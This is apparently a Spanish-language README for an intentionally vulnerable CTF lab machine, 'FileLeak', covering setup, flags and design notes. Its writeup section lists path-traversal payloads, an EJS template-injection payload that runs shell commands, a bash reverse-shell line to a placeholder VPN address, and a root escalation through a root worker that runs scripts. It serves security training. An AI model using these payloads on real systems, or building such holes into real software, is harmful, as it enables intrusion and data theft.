# FileLeak — Máquina vulnerable 2

> ⚠️ **Entorno deliberadamente vulnerable.** Esta imagen contiene fallos de
> seguridad **intencionales** (Path Traversal, LFI→SSTI→RCE, escalada a root) con
> fines educativos. Está pensada **exclusivamente** para ejecutarse dentro del
> laboratorio aislado del motor de DominioHackCTF: contenedor efímero bajo
> **gVisor (`runsc`)**, en una red bridge **sin salida a internet ni acceso al
> host**. **No** desplegar en una red real ni ejecutar fuera del laboratorio.

Dificultad: **Easy–Medium**. Especificación completa en `FILELEAK.md`.

## Estado

**Completa y probada (bajo gVisor, cadena verificada de extremo a extremo).**
Gestor documental ficticio ("DocuAndes") en Node.js + Express + EJS. La app corre
como usuario **sin privilegios** (`appuser`); un **worker de mantenimiento corre
como root**.

1. **Path Traversal** en `GET /download?file=` → lectura arbitraria de archivos
   como `appuser` (flag de usuario, código fuente, `.env`).
2. **LFI → SSTI → RCE**: `POST /notes` guarda contenido del usuario; el visor
   `GET /templates/preview?name=` lo **interpreta con EJS**. Renderizar una nota
   maliciosa ejecuta código ⇒ RCE como `appuser` ⇒ **reverse shell**.
3. **Escalada a root**: el worker de mantenimiento ejecuta como root los scripts
   que `appuser` deje en `tasks/` ⇒ lectura de `/root/root.txt`.

A diferencia de VulneraWeb, el hilo conductor es LFI/Path Traversal, pero **sí
culmina en ejecución de código y shell** (la LFI es el medio para el RCE).

## Ejecutar en un solo paso

```bash
cd docker/Machines/FileLeak
docker compose up --build        # construye y levanta (bajo gVisor, en 127.0.0.1:8082)
# ... probar en http://localhost:8082
docker compose down              # detener y eliminar
```

## Estructura

```
FileLeak/
├── Dockerfile              Node 20 + Express + EJS; appuser (web) + worker root
├── docker-compose.yml      Ejecución local (127.0.0.1:8082, runsc)
├── scripts/entrypoint.sh   Worker root (ejecuta tasks/*.sh) + arranca la app como appuser
├── flags/
│   ├── user.txt            Path Traversal en /download (../user.txt)
│   └── root.txt            Tras RCE + escalada (solo root: /root/root.txt)
└── src/
    ├── server.js           App Express (traversal + /notes + /templates/preview EJS)
    ├── package.json        express + ejs
    ├── reports/            Directorio "autorizado" de descargas
    ├── templates/          Plantillas del visor (bienvenida, notas-internas)
    └── .env                Credenciales de un servicio secundario (pista)
```

## Cadena de explotación (writeup resumido)

1. **Recon:** la portada lista reportes vía `/download?file=`.
2. **Path Traversal** en `/download`:
   - `?file=../../../../etc/passwd` → confirma lectura arbitraria.
   - `?file=../user.txt` → **flag de usuario**.
   - `?file=../server.js` → código fuente: revela `/notes` y `/templates/preview`.
   - `?file=../.env` → credenciales de un servicio secundario (pista).
   - `?file=../../../root/root.txt` → **denegado** (appuser): la flag root exige RCE.
3. **LFI → SSTI → RCE:**
   - `POST /notes` con una plantilla EJS maliciosa, p. ej.
     `<% process.mainModule.require("child_process").execSync("…") %>`.
   - `GET /templates/preview?name=../data/notes/<id>` → EJS ejecuta el código ⇒ RCE como `appuser`.
   - Reverse shell: `bash -i >& /dev/tcp/<ip_vpn>/<puerto> 0>&1` (la red del lab permite lab→usuario).
4. **Escalada a root:** dejar un script en `tasks/` (p. ej. `cat /root/root.txt`);
   el worker root lo ejecuta ⇒ **flag de root**.

## Flags

| Flag | Dónde | Cómo se obtiene |
|---|---|---|
| `user.txt` | `/opt/docuandes/user.txt` | Path Traversal en `/download` (`../user.txt`) |
| `root.txt` | `/root/root.txt` | RCE (SSTI) → shell → escalada vía el worker root |

Las flags viven en texto plano **solo** dentro de la imagen. En la base de datos
de la plataforma se guarda únicamente su hash (SHA-256 + salt).

## Registro en el sistema

| Campo | Valor |
|---|---|
| Nombre | FileLeak |
| Slug | `fileleak` |
| Imagen Docker | `fileleak:latest` |
| Puerto interno | `3000` |
| Categoría | `lfi` |
| Dificultad | `easy` (o `medium`) |

Ver `docs/CREAR_MAQUINAS.md` para el alta por el panel admin (crear máquina,
cargar las dos flags, activar). La imagen debe construirse en el backend
(`docker build -t fileleak:latest .`) antes de iniciar el lab.

## Notas de diseño

- **Un solo contenedor** Node.js + Express + EJS (modelo "llegar y levantar").
- **Sin persistencia**: estado limpio en cada arranque (modelo efímero del motor).
- La app corre como **appuser** (sin privilegios): el path traversal por sí solo
  no alcanza los archivos de root, obligando al RCE + escalada.
- **gVisor**: la escalada evita `sudo`/setuid (no honrados bajo `runsc`, H-12);
  usa un worker root que ejecuta scripts de un directorio escribible por `appuser`.
- El RCE exige **reverse shell** (el contenedor no publica puertos: se llega por
  VPN y la red del lab permite lab→usuario, ver POC_RED).
